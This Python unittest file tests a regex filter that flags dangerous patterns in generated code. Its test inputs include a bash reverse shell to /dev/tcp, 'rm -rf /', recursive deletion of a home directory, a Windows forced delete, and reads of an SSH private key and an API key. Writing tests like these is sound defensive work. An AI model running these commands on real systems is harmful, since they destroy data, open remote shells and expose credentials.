#!/usr/bin/env python3
r"""Tests for the regex output filter.

The filter is a review aid, not a sandbox. These tests check the documented
rules and the allow/block policy; they do not execute generated code.

Run from the repository root:
    python -m unittest discover -s slm-engineering\01_benchmark\current\demo\tests -v
"""

from __future__ import annotations

import sys
import unittest
from pathlib import Path

DEMO_DIR = Path(__file__).resolve().parents[1]
if str(DEMO_DIR) not in sys.path:
    sys.path.insert(0, str(DEMO_DIR))

import output_filter  # noqa: E402


class OutputFilterTests(unittest.TestCase):
    def scan(self, text: str) -> output_filter.FilterResult:
        return output_filter.scan_text(text)

    def rules(self, result: output_filter.FilterResult) -> set[str]:
        return {flag.rule for flag in result.flags}

    def test_safe_code_is_allowed(self) -> None:
        result = self.scan(
            "```python\n"
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
            "```\n"
        )
        self.assertTrue(result.allowed)
        self.assertTrue(result.has_code_block)
        self.assertEqual(result.flags, [])

    def test_re_compile_is_not_a_builtin_compile(self) -> None:
        result = self.scan("import re\npattern = re.compile(r'\\d+')\n")
        self.assertTrue(result.allowed)
        self.assertNotIn("dynamic_compile", self.rules(result))

    def test_ast_literal_eval_is_allowed(self) -> None:
        result = self.scan("import ast\nvalue = ast.literal_eval(text)\n")
        self.assertTrue(result.allowed)
        self.assertNotIn("dynamic_eval", self.rules(result))

    def test_model_eval_is_not_dynamic_eval(self) -> None:
        result = self.scan("model.eval()\n")
        self.assertTrue(result.allowed)
        self.assertNotIn("dynamic_eval", self.rules(result))

    def test_eval_is_blocked(self) -> None:
        result = self.scan("result = eval(user_input)\n")
        self.assertFalse(result.allowed)
        self.assertIn("dynamic_eval", self.rules(result))

    def test_exec_is_blocked(self) -> None:
        result = self.scan("exec(payload)\n")
        self.assertFalse(result.allowed)
        self.assertIn("dynamic_exec", self.rules(result))

    def test_builtin_compile_is_blocked(self) -> None:
        result = self.scan("code = compile(source, '<x>', 'exec')\n")
        self.assertFalse(result.allowed)
        self.assertIn("dynamic_compile", self.rules(result))

    def test_os_system_is_blocked(self) -> None:
        result = self.scan("import os\nos.system('rm -rf /')\n")
        self.assertFalse(result.allowed)
        self.assertIn("os_system", self.rules(result))

    def test_subprocess_and_shell_true_are_blocked(self) -> None:
        result = self.scan(
            "import subprocess\n"
            "subprocess.run(['ls'], shell=True)\n"
        )
        self.assertFalse(result.allowed)
        self.assertIn("subprocess", self.rules(result))
        self.assertIn("shell_true", self.rules(result))

    def test_rmtree_is_blocked(self) -> None:
        result = self.scan("import shutil\nshutil.rmtree('/home/user')\n")
        self.assertFalse(result.allowed)
        self.assertIn("destructive_fs", self.rules(result))

    def test_network_is_blocked(self) -> None:
        result = self.scan("import requests\nrequests.get('http://x')\n")
        self.assertFalse(result.allowed)
        self.assertIn("network", self.rules(result))

    def test_socket_create_connection_is_blocked(self) -> None:
        result = self.scan(
            "import socket\nsocket.create_connection(('example.com', 80))\n"
        )
        self.assertFalse(result.allowed)
        self.assertIn("network", self.rules(result))

    def test_aiohttp_is_blocked(self) -> None:
        result = self.scan("import aiohttp\naiohttp.ClientSession()\n")
        self.assertFalse(result.allowed)
        self.assertIn("network", self.rules(result))

    def test_pickle_loads_is_blocked(self) -> None:
        result = self.scan("import pickle\npickle.loads(data)\n")
        self.assertFalse(result.allowed)
        self.assertIn("unsafe_deserialization", self.rules(result))

    def test_ssh_key_access_is_blocked(self) -> None:
        result = self.scan("path = '/home/user/.ssh/id_rsa'\n")
        self.assertFalse(result.allowed)
        self.assertIn("ssh_keys", self.rules(result))

    def test_credential_access_is_blocked(self) -> None:
        result = self.scan("key = os.environ['OPENAI_API_KEY']\n")
        self.assertFalse(result.allowed)
        self.assertIn("credentials", self.rules(result))

    def test_reverse_shell_is_blocked(self) -> None:
        result = self.scan("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n")
        self.assertFalse(result.allowed)
        self.assertIn("reverse_shell", self.rules(result))

    def test_windows_destructive_command_is_blocked(self) -> None:
        result = self.scan("del /f /q C:\\important.txt\n")
        self.assertFalse(result.allowed)
        self.assertIn("windows_destructive", self.rules(result))

    def test_medium_file_write_warns_but_does_not_block(self) -> None:
        result = self.scan("with open('out.txt', 'w') as handle:\n    handle.write('x')\n")
        self.assertTrue(result.allowed)
        self.assertIn("file_write", self.rules(result))
        self.assertFalse(any(flag.severity == "high" for flag in result.flags))

    def test_unfenced_text_is_scanned(self) -> None:
        result = self.scan("result = eval(user_input)\n")
        self.assertFalse(result.allowed)
        self.assertFalse(result.has_code_block)

    def test_only_first_fenced_block_is_scanned(self) -> None:
        result = self.scan(
            "Some prose with eval( in it.\n"
            "```python\n"
            "def add(a, b):\n"
            "    return a + b\n"
            "```\n"
            "More prose with exec( in it.\n"
        )
        self.assertTrue(result.allowed)
        self.assertEqual(result.flags, [])

    def test_flags_are_capped_per_rule(self) -> None:
        result = self.scan("eval(a)\neval(b)\neval(c)\neval(d)\n")
        self.assertFalse(result.allowed)
        self.assertEqual(
            sum(flag.rule == "dynamic_eval" for flag in result.flags), 3
        )

    def test_json_dict_does_not_include_code_by_default(self) -> None:
        result = self.scan("eval(x)\n")
        data = result.as_dict()
        self.assertNotIn("code", data)
        self.assertFalse(data["allowed"])
        self.assertEqual(data["high_flag_count"], 1)

    def test_render_text_reports_blocked(self) -> None:
        result = self.scan("eval(x)\n")
        text = output_filter.render_text(result)
        self.assertIn("filter: BLOCKED", text)
        self.assertIn("dynamic_eval", text)


if __name__ == "__main__":
    unittest.main()
